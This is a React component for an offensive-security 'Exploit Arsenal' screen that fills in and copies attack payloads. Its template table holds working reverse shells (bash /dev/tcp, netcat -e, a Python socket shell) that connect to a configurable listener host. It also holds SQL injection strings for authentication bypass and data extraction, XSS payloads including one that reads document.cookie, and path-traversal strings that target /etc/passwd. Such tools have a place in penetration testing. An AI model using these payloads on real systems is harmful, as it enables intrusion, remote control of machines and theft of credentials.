import React, { useState } from 'react';
import { ShieldAlert, Crosshair, Copy, Check, Server, GitBranch } from 'lucide-react';

const PAYLOAD_CATEGORIES = [
  { id: 'rev_shell', label: 'Reverse Shells' },
  { id: 'sqli', label: 'SQL Injection' },
  { id: 'xss', label: 'Cross-Site Scripting' },
  { id: 'lfi', label: 'Local File Inclusion' },
];

const PAYLOAD_TEMPLATES: Record<string, { name: string, template: string, desc: string }[]> = {
  'rev_shell': [
    { name: 'Bash (TCP)', template: 'bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1', desc: 'Standard bash reverse shell.' },
    { name: 'Netcat (Traditional)', template: 'nc -e /bin/sh {LHOST} {LPORT}', desc: 'Requires nc with -e flag support.' },
    { name: 'Python (PTY)', template: 'python3 -c \'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{LHOST}",{LPORT}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);\'', desc: 'Spawns a full TTY shell.' },
  ],
  'sqli': [
    { name: 'Auth Bypass (Generic)', template: "' OR 1=1 --", desc: 'Basic authentication bypass.' },
    { name: 'UNION Select (MySQL)', template: "' UNION SELECT 1,2,3,version(),5 -- -", desc: 'Determine column count and extract version.' },
    { name: 'Time-Based Blind', template: "'; WAITFOR DELAY '0:0:5'--", desc: 'Time delay for blind SQLi testing.' },
  ],
  'xss': [
    { name: 'Basic Alert', template: "<script>alert('XSS')</script>", desc: 'Standard proof of concept.' },
    { name: 'Image Error (No Script tag)', template: "<img src=x onerror=alert(document.cookie)>", desc: 'Bypasses basic script tag filters.' },
  ],
  'lfi': [
    { name: 'Basic Traversal (Linux)', template: "../../../../etc/passwd", desc: 'Attempt to read the passwd file.' },
    { name: 'Null Byte Bypass', template: "../../../../etc/passwd%00", desc: 'Bypass basic extension appending.' },
  ]
};

export const ArsenalView: React.FC = () => {
  const [activeCategory, setActiveCategory] = useState('rev_shell');
  const [lhost, setLhost] = useState('10.0.1.4');
  const [lport, setLport] = useState('4444');
  const [copiedId, setCopiedId] = useState<string | null>(null);

  const handleCopy = (text: string, id: string) => {
    navigator.clipboard.writeText(text);
    setCopiedId(id);
    setTimeout(() => setCopiedId(null), 2000);
  };

  const generatePayload = (template: string) => {
    return template.replace(/{LHOST}/g, lhost).replace(/{LPORT}/g, lport);
  };

  return (
    <div className="flex flex-col h-full w-full max-w-5xl mx-auto pt-4 font-mono overflow-y-auto custom-scroll pr-4 pb-12">
      {/* Header */}
      <div className="flex items-end justify-between mb-8 pb-4 border-b border-green-900/50 shrink-0">
        <div>
          <h2 className="text-xl font-bold text-green-500 tracking-widest drop-shadow-[0_0_5px_rgba(0,255,65,0.8)]">Exploit Arsenal</h2>
          <p className="text-[10px] text-green-700 mt-1 uppercase tracking-widest font-bold">Payload Generation & Tactical Tools</p>
        </div>
        <div className="flex items-center gap-2 bg-[#020502] border border-green-900/50 px-3 py-1.5 rounded-sm shadow-[inset_0_0_10px_rgba(0,255,65,0.05)]">
          <ShieldAlert size={14} className="text-rose-500 drop-shadow-[0_0_5px_rgba(225,29,72,0.8)] animate-pulse" />
          <span className="text-[10px] text-rose-500 uppercase tracking-widest font-bold drop-shadow-[0_0_2px_rgba(225,29,72,0.5)]">Offensive Capabilities Active</span>
        </div>
      </div>

      <div className="flex gap-8">
        
        {/* Left Sidebar: Categories & Config */}
        <div className="w-64 shrink-0 flex flex-col gap-6">
          
          {/* Target Configuration */}
          <div className="bg-[#020502] border border-green-900/40 p-4 rounded-sm flex flex-col gap-4 shadow-[0_0_20px_rgba(0,255,65,0.02)]">
            <h3 className="text-[10px] font-bold uppercase tracking-widest text-green-700 border-b border-green-900/30 pb-2 mb-2 flex items-center gap-2">
              <Server size={12} />
              Local Listener Config
            </h3>
            
            <div>
              <label className="text-[9px] text-green-700 uppercase tracking-widest block mb-1">LHOST (Local IP)</label>
              <input 
                type="text" 
                value={lhost}
                onChange={(e) => setLhost(e.target.value)}
                className="w-full bg-black border border-green-900/50 text-green-400 text-xs px-3 py-2 outline-none focus:border-green-500 transition-colors shadow-[inset_0_0_10px_rgba(0,255,65,0.05)] font-mono"
              />
            </div>
            
            <div>
              <label className="text-[9px] text-green-700 uppercase tracking-widest block mb-1">LPORT (Local Port)</label>
              <input 
                type="text" 
                value={lport}
                onChange={(e) => setLport(e.target.value)}
                className="w-full bg-black border border-green-900/50 text-green-400 text-xs px-3 py-2 outline-none focus:border-green-500 transition-colors shadow-[inset_0_0_10px_rgba(0,255,65,0.05)] font-mono"
              />
            </div>
          </div>

          {/* Categories */}
          <div className="flex flex-col gap-1">
            <h3 className="text-[10px] font-bold uppercase tracking-widest text-green-700 border-b border-green-900/30 pb-2 mb-2 flex items-center gap-2">
              <GitBranch size={12} />
              Payload Vectors
            </h3>
            {PAYLOAD_CATEGORIES.map(cat => (
              <button
                key={cat.id}
                onClick={() => setActiveCategory(cat.id)}
                className={`text-left px-3 py-2 text-xs font-bold uppercase tracking-widest transition-colors rounded-sm border ${
                  activeCategory === cat.id 
                    ? 'bg-green-900/30 text-green-400 border-green-500/30 shadow-[inset_2px_0_0_rgba(0,255,65,0.8)]' 
                    : 'bg-transparent text-green-800 border-transparent hover:bg-green-900/20 hover:text-green-600'
                }`}
              >
                {cat.label}
              </button>
            ))}
          </div>

        </div>

        {/* Right Content: Payloads */}
        <div className="flex-1 flex flex-col gap-4">
          <div className="flex items-center gap-2 text-green-500 mb-2">
            <Crosshair size={16} className="drop-shadow-[0_0_5px_rgba(0,255,65,0.8)]" />
            <h3 className="text-sm font-bold uppercase tracking-widest">
              {PAYLOAD_CATEGORIES.find(c => c.id === activeCategory)?.label}
            </h3>
          </div>

          <div className="flex flex-col gap-4">
            {PAYLOAD_TEMPLATES[activeCategory]?.map((payload, idx) => {
              const generated = generatePayload(payload.template);
              const isCopied = copiedId === `${activeCategory}-${idx}`;
              
              return (
                <div key={idx} className="bg-[#020502] border border-green-900/40 rounded-sm overflow-hidden shadow-[0_0_20px_rgba(0,255,65,0.02)] transition-all hover:border-green-900/80">
                  <div className="bg-[#001100] px-4 py-2 border-b border-green-900/30 flex items-center justify-between">
                    <div>
                      <span className="text-xs font-bold text-green-500 tracking-widest uppercase">{payload.name}</span>
                      <p className="text-[9px] text-green-700 uppercase tracking-wider mt-0.5">{payload.desc}</p>
                    </div>
                    <button 
                      onClick={() => handleCopy(generated, `${activeCategory}-${idx}`)}
                      className={`flex items-center justify-center p-2 rounded-sm border transition-all ${
                        isCopied 
                          ? 'bg-green-900/40 border-green-500 text-green-400 shadow-[0_0_10px_rgba(0,255,65,0.4)]' 
                          : 'bg-black border-green-900/50 text-green-600 hover:text-green-400 hover:border-green-500'
                      }`}
                      title="Copy to clipboard"
                    >
                      {isCopied ? <Check size={14} /> : <Copy size={14} />}
                    </button>
                  </div>
                  <div className="p-4 bg-black relative group">
                    <pre className="overflow-x-auto custom-scroll pb-2">
                      <code className="text-xs text-green-400 leading-relaxed font-mono whitespace-pre-wrap break-all">
                        {generated}
                      </code>
                    </pre>
                  </div>
                </div>
              );
            })}
          </div>
        </div>

      </div>
    </div>
  );
};
